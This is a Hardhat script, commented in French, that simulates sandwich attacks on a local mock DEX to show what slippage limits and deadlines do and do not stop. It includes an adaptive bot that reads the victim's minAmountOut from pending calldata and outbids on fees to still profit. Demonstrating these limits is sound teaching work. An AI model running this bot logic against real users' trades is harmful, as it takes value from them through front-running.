// Sandwich contre MiniDEXSecure : protection et limites (local uniquement)
// Lancer : npx hardhat run scripts/attack-sandwich-secure.js
const { ethers } = require("hardhat");
const m = require("./utils/mempool");
const { findBestAmount } = require("./utils/sandwich");

const BOT_MAX_AMOUNT = ethers.parseEther("20"); // même montant que l'attaque d'origine
const VICTIM_AMOUNT = ethers.parseEther("10");
const SLIPPAGE_PERCENT = 1n; // baisse maximale acceptée par la victime
const GAS_LIMIT = 200000n;

const tokens = (value) => `${ethers.formatEther(value)} MTK`;

// adaptive = false : bot d'origine, qui ignore minAmountOut
// adaptive = true  : bot qui lit minAmountOut dans le calldata et réduit son achat
async function runBot(bot, dex, adaptive) {
  const { tx, call } = await m.findPendingCall(bot, dex, "swapEthForToken");
  const [minAmountOut, deadline] = call.args;
  const x = await dex.reserveEth();
  const y = await dex.reserveToken();

  let amount = BOT_MAX_AMOUNT;
  if (adaptive) {
    amount = await findBestAmount(dex, BigInt(tx.value), minAmountOut, BOT_MAX_AMOUNT);
    console.log(`\n[BOT] minAmountOut lu dans le calldata : ${tokens(minAmountOut)}`);
  }
  console.log(`\n[BOT] Achat avant la victime : ${m.ether(amount)}`);

  const botTokens = await dex.getAmountOut(amount, x, y);
  const nonce = await ethers.provider.getTransactionCount(bot.address, "pending");
  await dex.connect(bot).swapEthForToken(1, deadline, {
    ...m.feesToOutbid(tx),
    value: amount,
    nonce,
  });
  await dex.connect(bot).swapTokenForEth(botTokens, 1, deadline, {
    ...m.feesToOutbid(tx),
    maxPriorityFeePerGas: m.getPriority(tx) / 2n,
    nonce: nonce + 1,
  });
}

// Nouveau DEX pour chaque scénario : 100 ETH et 100 000 jetons
async function deployDex(owner, bot) {
  const tokenReserve = ethers.parseEther("100000");
  const token = await ethers.deployContract("MockToken");
  const dex = await ethers.deployContract("MiniDEXSecure", [await token.getAddress()]);
  await token.mint(owner.address, tokenReserve);
  await token.approve(dex, tokenReserve);
  const { timestamp } = await ethers.provider.getBlock("latest");
  await dex.addLiquidity(tokenReserve, tokenReserve, timestamp + 300, {
    value: ethers.parseEther("100"),
  });
  await token.connect(bot).approve(dex, ethers.MaxUint256);
  return { token, dex };
}

// La victime calcule ses protections hors chaîne, AVANT d'envoyer sa transaction
async function sendVictimSwap(dex, victim) {
  const expected = await dex.getAmountOut(
    VICTIM_AMOUNT,
    await dex.reserveEth(),
    await dex.reserveToken()
  );
  const minAmountOut = (expected * (100n - SLIPPAGE_PERCENT)) / 100n;
  const block = await ethers.provider.getBlock("latest");
  const deadline = block.timestamp + 300; // 5 minutes

  const tx = await dex.connect(victim).swapEthForToken(minAmountOut, deadline, {
    value: VICTIM_AMOUNT,
    maxPriorityFeePerGas: ethers.parseUnits("2", "gwei"),
    maxFeePerGas: ethers.parseUnits("100", "gwei"),
    gasLimit: GAS_LIMIT,
  });
  console.log(`Victime : attendu ${tokens(expected)}, minimum ${tokens(minAmountOut)}`);
  return { tx, expected, minAmountOut };
}

async function sandwichScenario(title, adaptive, signers, names) {
  const [owner, victim, bot] = signers;
  console.log(`\n\n=== ${title} ===`);
  const { token, dex } = await deployDex(owner, bot);
  const botBefore = await ethers.provider.getBalance(bot);

  await m.stopMining();
  const { tx, expected, minAmountOut } = await sendVictimSwap(dex, victim);
  await runBot(bot, dex, adaptive);
  await m.printMempool(dex, names);
  await m.mineBlock();
  await m.printBlock(dex, names);
  await m.restoreMining();

  const received = await token.balanceOf(victim);
  const profit = (await ethers.provider.getBalance(bot)) - botBefore;
  console.log("\n--- Résultat ---");
  console.log(`Victime, jetons reçus       : ${tokens(received)}`);
  if (received > 0n) {
    const loss = expected - received;
    console.log(
      `Victime, perte              : ${tokens(loss)} (${Number((loss * 10000n) / expected) / 100} %)`
    );
  } else {
    console.log("Victime, swap annulé        : ses 10 ETH ne sont pas dépensés");
    console.log(`Victime, gas payé pour rien : ${m.ether(await m.getGasCost(tx.hash))}`);
  }
  console.log(`Bot, bilan gas compris      : ${m.ether(profit)} (hors approve)`);
  if (received > 0n && received < minAmountOut) throw new Error("minAmountOut non respecté");
  return { received, profit };
}

async function deadlineScenario(signers, names) {
  const [owner, victim, bot] = signers;
  console.log("\n\n=== SCÉNARIO 3 : transaction minée trop tard ===");
  const { token, dex } = await deployDex(owner, bot);
  await m.stopMining();
  await sendVictimSwap(dex, victim);
  console.log("La transaction attend 10 minutes, avec une deadline de 5 minutes");
  await ethers.provider.send("evm_increaseTime", [600]);
  await m.mineBlock();
  await m.printBlock(dex, names);
  await m.restoreMining();
  if ((await token.balanceOf(victim)) !== 0n) throw new Error("La deadline a échoué");
}

async function main() {
  await m.checkLocalNetwork();
  const signers = await ethers.getSigners();
  const names = {
    [signers[1].address.toLowerCase()]: "VICTIME",
    [signers[2].address.toLowerCase()]: "BOT",
  };

  const first = await sandwichScenario(
    "SCÉNARIO 1 : même sandwich de 20 ETH", false, signers, names
  );
  if (first.received !== 0n || first.profit >= 0n) throw new Error("Scénario 1 inattendu");

  const second = await sandwichScenario(
    "SCÉNARIO 2 : bot qui s'adapte à minAmountOut", true, signers, names
  );
  if (second.received === 0n || second.profit <= 0n) throw new Error("Scénario 2 inattendu");

  await deadlineScenario(signers, names);
}

main()
  .catch((error) => {
    console.error(error);
    process.exitCode = 1;
  })
  .finally(() => m.restoreMining());
